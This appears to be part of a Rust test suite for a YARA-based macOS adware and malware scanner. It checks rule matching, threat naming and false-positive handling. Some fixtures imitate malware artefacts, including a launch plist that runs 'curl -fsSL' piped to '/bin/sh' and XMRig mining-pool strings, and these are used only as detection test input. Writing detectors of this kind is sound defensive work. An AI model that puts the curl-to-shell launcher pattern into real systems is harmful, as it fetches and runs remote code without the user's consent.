    fn into_threat_info_uses_family_name() {
        let m = YaraMatch {
            path: PathBuf::from("/tmp/x"),
            rule_id: "SomeRule".into(),
            namespace: "default".into(),
            tags: Vec::new(),
            severity: ThreatSeverity::High,
            category: ThreatCategory::Adware,
            description: "desc".into(),
            family: Some("Shlayer".into()),
        };
        let t = m.into_threat_info();
        assert_eq!(t.threat_name, "YARA: Shlayer");
        assert_eq!(t.matched_rule, "yara/SomeRule");
        assert_eq!(t.severity, ThreatSeverity::High);
    }

    #[test]
    fn into_threat_info_respects_namespace() {
        let m = YaraMatch {
            path: PathBuf::from("/tmp/x"),
            rule_id: "Rule1".into(),
            namespace: "vendor_bundle".into(),
            tags: Vec::new(),
            severity: ThreatSeverity::Medium,
            category: ThreatCategory::Malware,
            description: "d".into(),
            family: None,
        };
        assert_eq!(
            m.into_threat_info().matched_rule,
            "yara/vendor_bundle/Rule1"
        );
    }

    #[test]
    fn parse_severity_and_category_is_case_insensitive() {
        assert_eq!(parse_severity("HIGH"), Some(ThreatSeverity::High));
        assert_eq!(
            parse_severity("  critical "),
            Some(ThreatSeverity::Critical)
        );
        assert_eq!(parse_severity("nonsense"), None);
        assert_eq!(
            parse_category("Cryptominer"),
            Some(ThreatCategory::Cryptominer)
        );
        assert_eq!(
            parse_category("browser-hijacker"),
            Some(ThreatCategory::BrowserHijacker)
        );
        assert_eq!(parse_category("unknown"), None);
    }

    #[test]
    fn default_bundle_detects_mackeeper_bundle_id() {
        let engine = YaraEngine::default_bundled().unwrap();
        let dir = tempdir().unwrap();
        let plist = dir.path().join("Info.plist");
        fs::write(
            &plist,
            b"<plist><key>CFBundleIdentifier</key><string>com.mackeeper.MacKeeper</string></plist>",
        )
        .unwrap();

        let hits = engine.scan_file(&plist).unwrap();
        assert!(
            hits.iter()
                .any(|h| h.rule_id == "Emerald_Adware_MacKeeper_BundleId"),
            "expected MacKeeper bundle rule to match, got {:?}",
            hits.iter().map(|h| &h.rule_id).collect::<Vec<_>>()
        );
    }

    #[test]
    fn default_bundle_ignores_context_free_security_research_text() {
        let engine = YaraEngine::default_bundled().unwrap();
        let cases: [(&str, &[u8]); 3] = [
            (
                "genieo-research.md",
                b"A security article quotes com.genieo.InstallMac as plain text.",
            ),
            (
                "mplayer-release-notes.txt",
                b"Release notes compare the historical MplayerX media player.",
            ),
            (
                "miner-research.md",
                b"Research notes discuss XMRig, randomx, and stratum+tcp://.",
            ),
        ];

        for (name, bytes) in cases {
            let hits = engine.scan_bytes(Path::new(name), bytes).unwrap();
            assert!(
                hits.is_empty(),
                "plain research text must not match bundled rules: {name} => {:?}",
                hits.iter().map(|hit| &hit.rule_id).collect::<Vec<_>>()
            );
        }
    }

    #[test]
    fn default_bundle_preserves_structurally_scoped_detection() {
        let engine = YaraEngine::default_bundled().unwrap();
        let genieo = engine
            .scan_bytes(
                Path::new("Info.plist"),
                b"<plist><key>CFBundleIdentifier</key><string>com.genieo.InstallMac</string></plist>",
            )
            .unwrap();
        assert!(genieo
            .iter()
            .any(|hit| hit.rule_id == "Emerald_Adware_Genieo_BundleId"));

        let adload = engine
            .scan_bytes(
                Path::new("launcher.plist"),
                b"<plist><key>ProgramArguments</key><string>curl -fsSL</string><string>| /bin/sh</string></plist>",
            )
            .unwrap();
        assert!(adload
            .iter()
            .any(|hit| hit.rule_id == "Emerald_Adware_Adload_Launcher"));

        let mut macho_miner = vec![0xcf, 0xfa, 0xed, 0xfe];
        macho_miner.extend_from_slice(b" XMRig randomx stratum+tcp://");
        let miner = engine.scan_bytes(Path::new("miner"), &macho_miner).unwrap();
        assert!(miner
            .iter()
            .any(|hit| hit.rule_id == "Emerald_Cryptominer_XMRig_Strings"));
    }
}
